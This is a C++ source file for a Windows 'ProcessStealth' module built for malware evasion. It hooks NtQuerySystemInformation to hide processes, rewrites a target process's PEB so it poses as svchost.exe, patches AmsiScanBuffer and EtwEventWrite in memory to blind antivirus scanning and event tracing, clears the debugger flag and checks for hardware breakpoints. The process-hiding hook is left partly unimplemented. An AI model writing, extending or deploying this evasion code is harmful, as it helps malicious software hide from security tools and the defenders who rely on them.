#include "process_stealth.h"
#include "../utils/cross_platform.h"
#include <iostream>

// Function pointers for original APIs
typedef NTSTATUS (WINAPI *pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (WINAPI *pNtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);

pNtQuerySystemInformation OriginalNtQuerySystemInformation = nullptr;
pNtQueryInformationProcess OriginalNtQueryInformationProcess = nullptr;

ProcessStealth::ProcessStealth() : m_hooksInstalled(false) {
    // Constructor
}

ProcessStealth::~ProcessStealth() {
    // Remove hooks if installed
    if (m_hooksInstalled) {
        // Cleanup hooks
    }
}

bool ProcessStealth::HideProcessFromTaskManager(DWORD processId) {
    // This requires kernel-mode access or sophisticated usermode techniques
    std::cout << "[INFO] Attempting to hide process " << processId << " from Task Manager" << std::endl;
    
    // Method 1: Hook NtQuerySystemInformation
    if (!m_hooksInstalled) {
        if (!HookNtQuerySystemInformation()) {
            return false;
        }
    }
    
    // Add to hidden processes list
    m_hiddenProcesses.push_back(processId);
    return true;
}

bool ProcessStealth::HideProcessFromPEB(DWORD processId) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        return false;
    }

    // Get PEB address
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pNtQueryInformationProcess NtQueryInformationProcess = 
        (pNtQueryInformationProcess)GetProcAddress(hNtdll, "NtQueryInformationProcess");
    
    NTSTATUS status = NtQueryInformationProcess(
        hProcess,
        ProcessBasicInformation,
        &pbi,
        sizeof(pbi),
        &returnLength
    );

    if (status != 0) {
        CloseHandle(hProcess);
        return false;
    }

    // Manipulate PEB to hide process name
    PEB peb;
    SIZE_T bytesRead;
    if (!ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead)) {
        CloseHandle(hProcess);
        return false;
    }

    // Read ProcessParameters
    RTL_USER_PROCESS_PARAMETERS processParams;
    if (!ReadProcessMemory(hProcess, peb.ProcessParameters, &processParams, sizeof(processParams), &bytesRead)) {
        CloseHandle(hProcess);
        return false;
    }

    // Modify ImagePathName to hide the process
    UNICODE_STRING fakeName;
    fakeName.Length = sizeof(L"svchost.exe") - sizeof(WCHAR);
    fakeName.MaximumLength = sizeof(L"svchost.exe");
    
    // Allocate memory for fake name
    LPVOID fakeNameBuffer = VirtualAllocEx(hProcess, NULL, fakeName.MaximumLength, MEM_COMMIT, PAGE_READWRITE);
    if (!fakeNameBuffer) {
        CloseHandle(hProcess);
        return false;
    }
    
    WriteProcessMemory(hProcess, fakeNameBuffer, L"svchost.exe", fakeName.MaximumLength, NULL);
    fakeName.Buffer = (PWSTR)fakeNameBuffer;
    
    // Update the ImagePathName in ProcessParameters
    SIZE_T offset = (BYTE*)&processParams.ImagePathName - (BYTE*)&processParams;
    WriteProcessMemory(hProcess, (BYTE*)peb.ProcessParameters + offset, &fakeName, sizeof(fakeName), NULL);

    CloseHandle(hProcess);
    return true;
}

bool ProcessStealth::ChangeProcessName(DWORD processId, const std::string& newName) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        return false;
    }

    // Convert to wide string
    std::wstring wNewName(newName.begin(), newName.end());
    
    // Similar to HideProcessFromPEB but with custom name
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pNtQueryInformationProcess NtQueryInformationProcess = 
        (pNtQueryInformationProcess)GetProcAddress(hNtdll, "NtQueryInformationProcess");
    
    NTSTATUS status = NtQueryInformationProcess(
        hProcess,
        ProcessBasicInformation,
        &pbi,
        sizeof(pbi),
        &returnLength
    );

    if (status != 0) {
        CloseHandle(hProcess);
        return false;
    }

    PEB peb;
    SIZE_T bytesRead;
    ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead);

    RTL_USER_PROCESS_PARAMETERS processParams;
    ReadProcessMemory(hProcess, peb.ProcessParameters, &processParams, sizeof(processParams), &bytesRead);

    // Create new name structure
    UNICODE_STRING newNameUnicode;
    newNameUnicode.Length = (USHORT)(wNewName.length() * sizeof(WCHAR));
    newNameUnicode.MaximumLength = newNameUnicode.Length + sizeof(WCHAR);
    
    LPVOID newNameBuffer = VirtualAllocEx(hProcess, NULL, newNameUnicode.MaximumLength, MEM_COMMIT, PAGE_READWRITE);
    WriteProcessMemory(hProcess, newNameBuffer, wNewName.c_str(), newNameUnicode.MaximumLength, NULL);
    newNameUnicode.Buffer = (PWSTR)newNameBuffer;
    
    // Update both ImagePathName and CommandLine
    SIZE_T imagePathOffset = (BYTE*)&processParams.ImagePathName - (BYTE*)&processParams;
    WriteProcessMemory(hProcess, (BYTE*)peb.ProcessParameters + imagePathOffset, &newNameUnicode, sizeof(newNameUnicode), NULL);

    CloseHandle(hProcess);
    return true;
}

bool ProcessStealth::HookNtQuerySystemInformation() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        return false;
    }

    PVOID targetFunction = GetProcAddress(hNtdll, "NtQuerySystemInformation");
    if (!targetFunction) {
        return false;
    }

    // Install inline hook
    return InstallInlineHook(targetFunction, (PVOID)HookedNtQuerySystemInformation, (PVOID*)&OriginalNtQuerySystemInformation);
}

bool ProcessStealth::BypassAMSI() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) {
        return false;
    }

    PVOID amsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!amsiScanBuffer) {
        return false;
    }

    // Patch AmsiScanBuffer to always return AMSI_RESULT_CLEAN
    DWORD oldProtect;
    if (!VirtualProtect(amsiScanBuffer, 10, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return false;
    }

    // mov eax, 0x80070057 (E_INVALIDARG) + ret
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    memcpy(amsiScanBuffer, patch, sizeof(patch));

    VirtualProtect(amsiScanBuffer, 10, oldProtect, &oldProtect);
    return true;
}

bool ProcessStealth::DisableETW() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        return false;
    }

    PVOID etwEventWrite = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!etwEventWrite) {
        return false;
    }

    // Patch EtwEventWrite to return immediately
    DWORD oldProtect;
    if (!VirtualProtect(etwEventWrite, 10, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return false;
    }

    // xor eax, eax + ret
    BYTE patch[] = { 0x33, 0xC0, 0xC3 };
    memcpy(etwEventWrite, patch, sizeof(patch));

    VirtualProtect(etwEventWrite, 10, oldProtect, &oldProtect);
    return true;
}

bool ProcessStealth::EnableAntiDebug() {
    // Multiple anti-debugging techniques
    
    // 1. PEB BeingDebugged flag
    HANDLE hProcess = GetCurrentProcess();
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pNtQueryInformationProcess NtQueryInformationProcess = 
        (pNtQueryInformationProcess)GetProcAddress(hNtdll, "NtQueryInformationProcess");
    
    NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength);
    
    // Clear BeingDebugged flag
    BYTE beingDebugged = 0;
    WriteProcessMemory(hProcess, (BYTE*)pbi.PebBaseAddress + 2, &beingDebugged, 1, NULL);

    // 2. Hardware breakpoint detection
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    GetThreadContext(GetCurrentThread(), &ctx);
    
    if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) {
        // Hardware breakpoints detected
        return false;
    }

    return true;
}

bool ProcessStealth::AcquireDebugPrivilege() {
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        return false;
    }

    TOKEN_PRIVILEGES tp;
    tp.PrivilegeCount = 1;
    LookupPrivilegeValueA(NULL, SE_DEBUG_NAME, &tp.Privileges[0].Luid);
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    bool result = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);
    
    return result && (GetLastError() != ERROR_NOT_ALL_ASSIGNED);
}

// Hook implementation
NTSTATUS WINAPI ProcessStealth::HookedNtQuerySystemInformation(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
) {
    NTSTATUS status = OriginalNtQuerySystemInformation(
        SystemInformationClass,
        SystemInformation,
        SystemInformationLength,
        ReturnLength
    );

    if (SystemInformationClass == 5) { // SystemProcessInformation
        // Filter out hidden processes from the list
        // Implementation would traverse the linked list and remove entries
        // This is simplified - full implementation requires careful list manipulation
    }

    return status;
}

bool ProcessStealth::InstallInlineHook(PVOID targetFunction, PVOID hookFunction, PVOID* originalFunction) {
    // Simplified inline hooking - production code would be more robust
    DWORD oldProtect;
    if (!VirtualProtect(targetFunction, 12, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return false;
    }

    // Save original bytes
    *originalFunction = VirtualAlloc(NULL, 12, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(*originalFunction, targetFunction, 12);

    // Install jump to hook
    BYTE jump[12];
    jump[0] = 0x48; // REX.W
    jump[1] = 0xB8; // MOV RAX, immediate
    *(ULONG64*)(jump + 2) = (ULONG64)hookFunction;
    jump[10] = 0xFF; // JMP RAX
    jump[11] = 0xE0;

    memcpy(targetFunction, jump, 12);
    VirtualProtect(targetFunction, 12, oldProtect, &oldProtect);

    return true;
}

PVOID ProcessStealth::GetNtdllFunction(const char* functionName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    return GetProcAddress(hNtdll, functionName);
}
